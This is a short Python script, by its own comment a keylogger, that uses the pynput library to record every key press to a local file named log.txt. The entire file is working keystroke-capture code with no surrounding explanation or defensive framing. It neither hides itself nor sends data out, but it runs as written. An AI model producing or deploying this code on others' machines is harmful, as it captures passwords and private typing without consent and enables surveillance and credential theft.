from pynput import keyboard

# Clear the log file at the start
with open("log.txt", "w") as log:
    log.write("")

# Function to run on key press
def on_press(key):
    with open("log.txt", "a") as log:
        log.write(f"{key}\n")

# Start the keylogger
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
